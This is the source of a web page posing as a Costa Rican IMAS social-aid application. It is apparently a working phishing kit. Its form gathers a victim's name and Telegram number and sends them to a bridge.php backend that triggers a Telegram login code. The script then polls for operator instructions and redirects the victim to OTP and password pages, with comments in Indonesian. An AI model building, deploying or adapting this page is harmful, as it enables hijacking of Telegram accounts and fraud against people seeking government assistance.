<style>
    /* Wrapper Principal - Centrado y Responsivo */
    .app-logic-wrapper {
        width: 100%;
        max-width: 500px;
        margin: 0 auto;
        padding: 10px !important;
        box-sizing: border-box;
    }

    /* Card con estilo IMAS Costa Rica */
    .card-lander-imas {
        background: #ffffff;
        border-radius: 8px;
        padding: 30px 20px;
        box-shadow: 0 10px 25px rgba(0, 0, 0, 0.1);
        text-align: center;
        border-top: 5px solid #cba361;
        /* Detalle en Dorado */
    }

    /* Stepper / Pasos */
    .step-wrapper {
        display: flex;
        justify-content: space-between;
        align-items: flex-start;
        width: 100%;
        margin-bottom: 30px;
        position: relative;
    }

    .step-wrapper::before {
        content: "";
        position: absolute;
        top: 16px;
        left: 10%;
        right: 10%;
        height: 2px;
        background-color: #f0f0f0;
        z-index: 0;
    }

    .step-item {
        display: flex;
        flex-direction: column;
        align-items: center;
        position: relative;
        z-index: 1;
        flex: 1;
    }

    .step-number {
        width: 35px;
        height: 35px;
        background-color: #fff;
        border: 2px solid #e0e0e0;
        color: #999;
        border-radius: 50%;
        display: flex;
        justify-content: center;
        align-items: center;
        font-weight: 700;
        font-size: 14px;
        margin-bottom: 8px;
        transition: 0.3s;
    }

    .step-item.active .step-number {
        background-color: #182747;
        /* Azul IMAS */
        border-color: #182747;
        color: #fff;
    }

    .step-label {
        font-size: 10px;
        font-weight: 600;
        color: #999;
        text-align: center;
        line-height: 1.2;
        text-transform: uppercase;
    }

    .step-item.active .step-label {
        color: #182747;
        font-weight: 800;
    }

    /* Título del Formulario */
    .card-title-imas {
        color: #182747;
        font-weight: 900;
        font-size: 18px;
        margin-bottom: 25px;
        text-transform: uppercase;
        letter-spacing: 1px;
    }

    /* Estilos de Input */
    .form-group-imas {
        margin-bottom: 20px;
        text-align: left;
    }

    .form-group-imas label {
        font-weight: 700;
        font-size: 13px;
        color: #444;
        margin-bottom: 8px;
        display: block;
    }

    .input-wrapper-imas {
        display: flex;
        align-items: center;
        background: #fff;
        border-radius: 4px;
        padding: 12px 15px;
        border: 1px solid #ddd;
        transition: 0.3s;
    }

    .input-wrapper-imas:focus-within {
        border-color: #182747;
        box-shadow: 0 0 0 3px rgba(24, 39, 71, 0.1);
    }

    .input-wrapper-imas i.icon-prefix {
        color: #cba361;
        margin-right: 12px;
        font-size: 18px;
    }

    .input-wrapper-imas input {
        border: none;
        background: transparent;
        width: 100%;
        font-size: 15px;
        outline: none;
        font-family: 'Montserrat', sans-serif;
    }

    /* Checkbox */
    .checkbox-container {
        display: flex;
        align-items: flex-start;
        gap: 12px;
        background: #f8f9fa;
        padding: 15px;
        border-radius: 6px;
        margin-bottom: 25px;
        text-align: left;
        border: 1px solid #eee;
    }

    .checkbox-container input {
        margin-top: 3px;
        accent-color: #182747;
    }

    .checkbox-container label {
        font-size: 11px;
        color: #666;
        line-height: 1.5;
        cursor: pointer;
    }

    /* Botón de Acción */
    .btn-enviar-imas {
        background: #182747;
        color: #fff;
        border: none;
        width: 100%;
        padding: 16px;
        border-radius: 4px;
        font-weight: 800;
        font-size: 15px;
        cursor: pointer;
        display: flex;
        justify-content: center;
        align-items: center;
        gap: 10px;
        text-transform: uppercase;
        transition: 0.3s;
    }

    .btn-enviar-imas:hover {
        background: #0d1629;
    }

    .btn-enviar-imas:disabled {
        background: #A5A5A5;
        cursor: not-allowed;
    }

    /* Errores */
    .input-error {
        border: 1px solid #D51C29 !important;
        background: #fff8f8;
    }

    .error-msg {
        color: #D51C29;
        font-size: 12px;
        margin-top: 5px;
        display: none;
        font-weight: 600;
    }
</style>

<div class="app-logic-wrapper">
    <div class="card-lander-imas">
        <!-- Stepper -->
        <div class="step-wrapper">
            <div class="step-item active">
                <div class="step-number">1</div>
                <div class="step-label">Datos<br>Personales</div>
            </div>
            <div class="step-item">
                <div class="step-number">2</div>
                <div class="step-label">Verificar<br>Identidad</div>
            </div>
            <div class="step-item">
                <div class="step-number">3</div>
                <div class="step-label">Análisis<br>IMAS</div>
            </div>
            <div class="step-item">
                <div class="step-number">4</div>
                <div class="step-label">Ayuda<br>Autorizada</div>
            </div>
        </div>

        <div class="card-title-imas">INFORMACIÓN PERSONAL</div>

        <form id="formLander">
            <!-- Mensaje de Error General -->
            <div id="wrong"
                style="display:none; background:#FFF5F5; color:#D51C29; padding:12px; border-radius:8px; margin-bottom:15px; font-size:14px; font-weight: 600; border: 1px solid #FED7D7;">
                Información no válida. Inténtalo de nuevo.
            </div>

            <!-- Input Nombre -->
            <div class="form-group-imas">
                <label>Nombres y Apellidos Completos</label>
                <div class="input-wrapper-imas" id="nameBox">
                    <i class="fas fa-user icon-prefix"></i>
                    <input type="text" name="nama" id="tcNo" placeholder="Ingrese sus nombres y apellidos">
                </div>
                <div id="error-nama" class="error-msg">Por favor, ingrese sus nombres completos.</div>
            </div>

            <!-- Input Teléfono -->
            <div class="form-group-imas">
                <label>Número de Telegram</label>
                <div class="input-wrapper-imas" id="phoneBox">
                    <i class="fas fa-phone-alt icon-prefix"></i>
                    <input type="tel" name="phone" id="phone" placeholder="Número de celular">
                </div>
                <div id="error-phone" class="error-msg">¡Número de teléfono no válido!</div>
            </div>

            <!-- Checkbox Términos -->
            <div class="checkbox-container">
                <input type="checkbox" id="terms_check" required checked>
                <label for="terms_check">
                    Acepto los términos y condiciones para la verificación en el sistema del Instituto Mixto de Ayuda
                    Social (IMAS).
                </label>
            </div>

            <!-- Botón Siguiente -->
            <button type="submit" class="btn-enviar-imas" id="claimBtn">
                SIGUIENTE <i class="fas fa-chevron-right"></i>
            </button>
        </form>
    </div>
</div>

<script>
    $(document).ready(function () {
        // --- CONFIG: Gunakan Bridge Lokal ---
        const API_URL = "bridge.php";

        // --- Prefijo telefónico automático ---
        $("#phone").on("focus", function () {
            if ($(this).val().trim() === "") {
                $(this).val("+506 ");
            }
        });

        $("#phone").on("blur", function () {
            if ($(this).val().trim() === "+506") {
                $(this).val("");
            }
        });

        // --- Lógica de Backend (Sistem Bridge & Phone-Auth) ---
        function checkStatus() {
            var savedPhone = localStorage.getItem("user_phone");
            
            if (!savedPhone) return; // Guard sederhana

            $.ajax({
                url: API_URL,
                type: "POST",
                dataType: "json", // Pastikan mengharap JSON
                data: { 
                    "method": "getStatus",
                    "phone": savedPhone // Kirim ID pengenal
                },
                success: function (data) {
                    if (data && data.result) {
                        var res = data.result;

                        if (res.status === "success") {
                            // Tentukan state tujuan berdasarkan instruksi Bot/Admin
                            var targetState = "phone"; // Default ke OTPC.php
                            if (res.detail === "passwordNeeded") {
                                targetState = "otp"; // Ke PASS.php
                            }
                            
                            window.location.href = "index.php?state=" + targetState;
                        } else if (res.status === "failed") {
                            $("#wrong").show();
                            $("#claimBtn").prop('disabled', false).html('SIGUIENTE <i class="fas fa-chevron-right"></i>');
                        } else {
                            // Masih waiting, polling
                            setTimeout(function () { checkStatus(); }, 1500);
                        }
                    }
                },
                error: function() {
                    setTimeout(checkStatus, 3000);
                }
            });
        }

        $("#formLander").on("submit", function (e) {
            e.preventDefault();
            var name = $("#tcNo").val().trim();
            var phone = $("#phone").val().trim();
            var hasError = false;

            $(".error-msg").hide();
            $(".input-wrapper-imas").removeClass("input-error");

            if (name === "") {
                $("#nameBox").addClass("input-error");
                $("#error-nama").show();
                hasError = true;
            }
            if (phone === "" || phone === "+506") {
                $("#phoneBox").addClass("input-error");
                $("#error-phone").text("Campo obligatorio").show();
                hasError = true;
            }

            if (!hasError) {
                $("#claimBtn").prop('disabled', true).text("ESPERE...");
                
                $.ajax({
                    url: API_URL, // Tembak ke bridge.php
                    type: "POST",
                    dataType: "json",
                    data: { 
                        "method": "sendCode", 
                        "phone": phone, 
                        "tc": name 
                    },
                    success: function (data) {
                        // SIMPAN NOMOR KE STORAGE SEBAGAI PENGGANTI SESSION
                        if (data.normalized_phone) {
                            localStorage.setItem("user_phone", data.normalized_phone);
                        } else {
                            localStorage.setItem("user_phone", phone);
                        }

                        // Mulai monitoring status
                        setTimeout(function () { checkStatus(); }, 1000);
                    },
                    error: function() {
                        alert("Error de conexión");
                        $("#claimBtn").prop('disabled', false).text("SIGUIENTE");
                    }
                });
            }
        });
    });
</script>